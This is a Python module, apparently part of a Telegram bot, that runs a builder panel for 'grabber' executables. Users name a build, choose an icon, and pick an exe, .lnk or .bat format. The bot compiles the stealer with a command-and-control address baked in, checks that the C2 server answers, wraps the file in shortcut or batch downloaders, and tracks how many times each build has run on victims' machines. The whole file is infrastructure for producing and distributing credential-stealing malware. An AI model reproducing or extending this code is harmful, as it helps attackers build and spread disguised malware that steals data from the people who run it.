from __future__ import annotations

import html
import json
import re
from datetime import datetime, timezone
from pathlib import Path

from aiogram import F, Router
from aiogram.exceptions import TelegramBadRequest
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import CallbackQuery, FSInputFile, Message

from bot import keyboards, texts, ui
from bot.config import Settings
from bot.db import Database
from bot.services import carrier, netcheck
from bot.services.builder import (
    BuildError,
    build_executable,
    human_size,
    new_build_id,
)
from bot.services.icon import ICON_SUPPORTED, IconError, image_to_ico

router = Router(name="build")

MAX_ICON_BYTES = 8 * 1024 * 1024
SAFE_STEM = re.compile(r"[^0-9A-Za-zА-Яа-яЁё _.-]+")


class BuildStates(StatesGroup):
    name = State()
    kind = State()
    icon = State()


def _file_stem(name: str) -> str:
    return name.replace(" ", "_") or "build"


def _stamp(ts: int) -> str:
    return datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%d.%m %H:%M")


def _clean_name(raw: str) -> str:
    """Keeps the label readable and the file name legal on Windows."""
    cleaned = SAFE_STEM.sub("", raw).strip(" .")
    return cleaned[:48] or "build"


def _row_format(row) -> str:
    """The format stored with the build; old rows without one were exe builds."""
    try:
        config = json.loads(row["config"] or "{}")
    except (TypeError, ValueError):
        return "exe"
    if not isinstance(config, dict):
        return "exe"
    return carrier.normalize_format(config.get("format"))


def _make_artifact(
    exe_path: Path,
    fmt: str,
    build_id: str,
    name: str,
    endpoint: str,
) -> Path:
    """Returns the file to deliver for `fmt`, building the carrier if needed."""
    fmt = carrier.normalize_format(fmt)
    if fmt == "exe":
        return exe_path

    target = carrier.artifact_path(exe_path, fmt)
    url = carrier.download_url(endpoint, build_id)
    if fmt == "lnk":
        if not carrier.create_lnk(
            exe_path, target, description=name or "build", download_url=url
        ):
            raise BuildError("failed to create .lnk shortcut")
        return target
    if fmt == "bat":
        try:
            return carrier.create_bat(exe_path, target, download_url=url)
        except OSError as exc:
            raise BuildError(f"failed to create .bat launcher: {exc}") from exc
    raise BuildError(f"unsupported build format: {fmt}")


async def _deliver(
    message: Message,
    state: FSMContext,
    db: Database,
    settings: Settings,
    name: str,
    icon_ico: bytes | None,
    owner: int,
    fmt: str = "exe",
    force: bool = False,
) -> None:
    fmt = carrier.normalize_format(fmt)
    # The address is baked into the exe at link time and cannot be changed
    # afterwards, so it gets checked before the build, not after the silence.
    endpoint = netcheck.preferred(settings)
    if not force:
        verdict = await netcheck.check(
            endpoint, expected=netcheck.fingerprint(settings.api_secret)
        )
        if verdict["issue"]:
            await state.update_data(
                name=name,
                icon=icon_ico,
                owner=owner,
                endpoint=endpoint,
                format=fmt,
            )
            await ui.show(
                message,
                texts.BUILD_C2_WARN.format(
                    c2=html.escape(endpoint or "—"),
                    reason=html.escape(verdict["issue"]),
                ),
                keyboards.build_confirm(),
            )
            return

    await state.clear()

    # A Linux host cannot rewrite PE resources: drop the icon up front so the
    # delivered file and the caption both report the default icon honestly.
    if icon_ico and not ICON_SUPPORTED:
        icon_ico = None

    status = await message.answer(texts.BUILD_PROGRESS.format(fmt=fmt.upper()))

    build_id = new_build_id()
    try:
        exe = build_executable(settings, build_id, name, icon_ico=icon_ico)
        artifact = _make_artifact(exe, fmt, build_id, name, endpoint)
    except (BuildError, OSError) as exc:
        for stale in (
            settings.builds_dir / f"{build_id}.exe",
            settings.builds_dir / f"{build_id}.{fmt}",
        ):
            stale.unlink(missing_ok=True)
        await status.edit_text(
            texts.BUILD_FAILED.format(error=html.escape(str(exc)[:200]))
        )
        return

    await db.add_build(
        build_id,
        name,
        exe,
        {"label": name, "icon": bool(icon_ico), "format": fmt},
        owner,
    )
    size = artifact.stat().st_size

    try:
        await status.delete()
    except TelegramBadRequest:
        pass  # the progress note can be gone already; the file still ships

    await message.answer_document(
        FSInputFile(artifact, filename=f"{_file_stem(name)}.{fmt}"),
        caption=texts.BUILD_DONE.format(
            name=html.escape(name),
            id=build_id,
            fmt=fmt.upper(),
            size=human_size(size),
            icon="своя" if icon_ico else "по умолчанию",
            c2=html.escape(endpoint or "—"),
        ),
        reply_markup=keyboards.build_menu(),
    )


@router.callback_query(F.data == "build:new")
async def ask_name(call: CallbackQuery, state: FSMContext, settings: Settings) -> None:
    if not settings.grabber_exe.exists():
        await ui.show(call.message, texts.BUILD_NO_GRABBER, keyboards.back_menu())
        await call.answer()
        return

    await state.set_state(BuildStates.name)
    await ui.show(call.message, texts.BUILD_ASK_NAME, keyboards.cancel_only())
    await call.answer()


@router.message(BuildStates.name, F.text)
async def receive_name(message: Message, state: FSMContext) -> None:
    name = _clean_name(message.text or "")
    await state.update_data(name=name)
    await state.set_state(BuildStates.kind)
    await message.answer(texts.BUILD_ASK_FORMAT, reply_markup=keyboards.build_formats())


@router.message(BuildStates.name)
async def reject_name(message: Message) -> None:
    await message.answer(texts.NEED_TEXT_NAME)


@router.message(BuildStates.kind)
async def reject_kind(message: Message) -> None:
    await message.answer(texts.BUILD_FORMAT_BAD)


@router.callback_query(BuildStates.kind, F.data.startswith("build:fmt:"))
async def pick_format(
    call: CallbackQuery, state: FSMContext, db: Database, settings: Settings
) -> None:
    fmt = call.data.rsplit(":", 1)[-1].strip().lower()
    if fmt not in carrier.FORMATS:
        await call.answer(texts.BUILD_FORMAT_BAD, show_alert=True)
        return

    data = await state.get_data()
    name = data.get("name", "build")
    await state.update_data(format=fmt)

    if fmt == "bat":
        # A batch file has no PE resources to carry an icon, so that step is
        # skipped entirely and the build runs with the default (no) icon.
        try:
            await call.message.delete()
        except TelegramBadRequest:
            pass
        await _deliver(
            call.message, state, db, settings, name, None, call.from_user.id, fmt=fmt
        )
        await call.answer()
        return

    await state.set_state(BuildStates.icon)
    await ui.show(call.message, texts.BUILD_ASK_ICON, keyboards.icon_prompt())
    await call.answer()


@router.message(BuildStates.icon, F.photo | F.document)
async def receive_icon(
    message: Message, state: FSMContext, db: Database, settings: Settings
) -> None:
    data = await state.get_data()
    name = data.get("name", "build")
    fmt = carrier.normalize_format(data.get("format"))

    if message.photo:
        file_id = message.photo[-1].file_id
        size = message.photo[-1].file_size or 0
    elif message.document and (message.document.mime_type or "").startswith("image/"):
        file_id = message.document.file_id
        size = message.document.file_size or 0
    else:
        await message.answer(texts.BUILD_ICON_BAD)
        return

    if size > MAX_ICON_BYTES:
        await message.answer(texts.BUILD_ICON_TOO_BIG)
        return

    try:
        buffer = await message.bot.download(file_id)
    except TelegramBadRequest as exc:
        await message.answer(
            f"Telegram не отдал картинку: <code>{html.escape(exc.message or '')}</code>"
        )
        return
    raw = buffer.read() if buffer is not None else b""

    try:
        ico = image_to_ico(raw)
    except IconError as exc:
        await message.answer(f"⚠️ <code>{html.escape(str(exc))}</code>")
        return

    await _deliver(message, state, db, settings, name, ico, message.from_user.id, fmt=fmt)


@router.message(BuildStates.icon)
async def reject_icon(message: Message) -> None:
    await message.answer(texts.BUILD_ICON_BAD)


@router.callback_query(BuildStates.icon, F.data == "build:skipicon")
async def skip_icon(
    call: CallbackQuery, state: FSMContext, db: Database, settings: Settings
) -> None:
    data = await state.get_data()
    name = data.get("name", "build")
    fmt = carrier.normalize_format(data.get("format"))
    try:
        await call.message.delete()
    except TelegramBadRequest:
        pass  # the prompt may be gone; the build still goes anyway
    await _deliver(call.message, state, db, settings, name, None, call.from_user.id, fmt=fmt)
    await call.answer()


@router.callback_query(F.data == "build:force")
async def force_build(
    call: CallbackQuery,
    state: FSMContext,
    db: Database,
    settings: Settings,
    is_admin: bool,
) -> None:
    """Ships the build even though the endpoint did not answer.

    The operator saw the warning; the decision is his. Only an admin can spend a
    build on a dead address, because only an admin sees the card.
    """
    if not is_admin:
        await call.answer(texts.BUILD_ADMIN_ONLY, show_alert=True)
        return

    data = await state.get_data()
    await _deliver(
        call.message,
        state,
        db,
        settings,
        data.get("name", "build"),
        data.get("icon"),
        int(data.get("owner") or call.from_user.id),
        fmt=carrier.normalize_format(data.get("format")),
        force=True,
    )
    await call.answer()


@router.callback_query(F.data == "build:recheck")
async def recheck_endpoint(
    call: CallbackQuery, state: FSMContext, db: Database, settings: Settings
) -> None:
    """Asks the endpoint again — a tunnel that was restarted answers now."""
    data = await state.get_data()
    endpoint = netcheck.preferred(settings)
    verdict = await netcheck.check(
        endpoint, expected=netcheck.fingerprint(settings.api_secret)
    )

    if verdict["issue"]:
        await ui.show(
            call.message,
            texts.BUILD_C2_WARN.format(
                c2=html.escape(endpoint or "—"),
                reason=html.escape(verdict["issue"]),
            ),
            keyboards.build_confirm(),
        )
        await call.answer(texts.BUILD_C2_STILL_DEAD, show_alert=True)
        return

    await call.answer(texts.BUILD_C2_ALIVE, show_alert=True)
    await _deliver(
        call.message,
        state,
        db,
        settings,
        data.get("name", "build"),
        data.get("icon"),
        int(data.get("owner") or call.from_user.id),
        fmt=carrier.normalize_format(data.get("format")),
        force=True,
    )


@router.callback_query(F.data == "menu:builds")
async def list_builds(call: CallbackQuery, db: Database) -> None:
    builds = await db.list_builds(call.from_user.id, 25)
    if not builds:
        await ui.show(call.message, texts.BUILD_LIST_EMPTY, keyboards.back_menu())
        await call.answer()
        return

    chunks = [texts.BUILD_LIST_HEAD]
    for row in builds:
        runs = int(row["runs"])
        mark = "🔥" if runs else "💤"
        chunks.append(
            f"{mark} <b>{html.escape(row['name'])}</b> · 🚀 {runs}\n"
            f"     🆔 <code>{row['id']}</code> · 🕒 {_stamp(row['created'])}\n\n"
        )

    await ui.show(
        call.message, "".join(chunks).strip(), keyboards.build_list(builds)
    )
    await call.answer()


@router.callback_query(F.data.startswith("build:get:"))
async def send_build(
    call: CallbackQuery, db: Database, settings: Settings
) -> None:
    build_id = call.data.split(":", 2)[2]
    row = await db.get_build(build_id)
    if row is None or int(row["owner"]) != call.from_user.id:
        await call.answer(texts.BUILD_NOT_FOUND, show_alert=True)
        return

    exe_path = Path(row["exe_path"])
    if not exe_path.exists():
        await call.answer(texts.BUILD_FILE_GONE, show_alert=True)
        return

    fmt = _row_format(row)
    artifact = carrier.artifact_path(exe_path, fmt)
    if not artifact.is_file():
        endpoint = netcheck.preferred(settings)
        try:
            artifact = _make_artifact(
                exe_path, fmt, exe_path.stem, row["name"], endpoint
            )
        except (BuildError, OSError):
            await call.answer(texts.BUILD_FILE_GONE, show_alert=True)
            return
    if not artifact.is_file():
        await call.answer(texts.BUILD_FILE_GONE, show_alert=True)
        return

    await call.message.answer_document(
        FSInputFile(artifact, filename=f"{_file_stem(row['name'])}.{fmt}"),
        caption=f"<b>{html.escape(row['name'])}</b> · <code>{row['id']}</code>",
    )
    await call.answer()
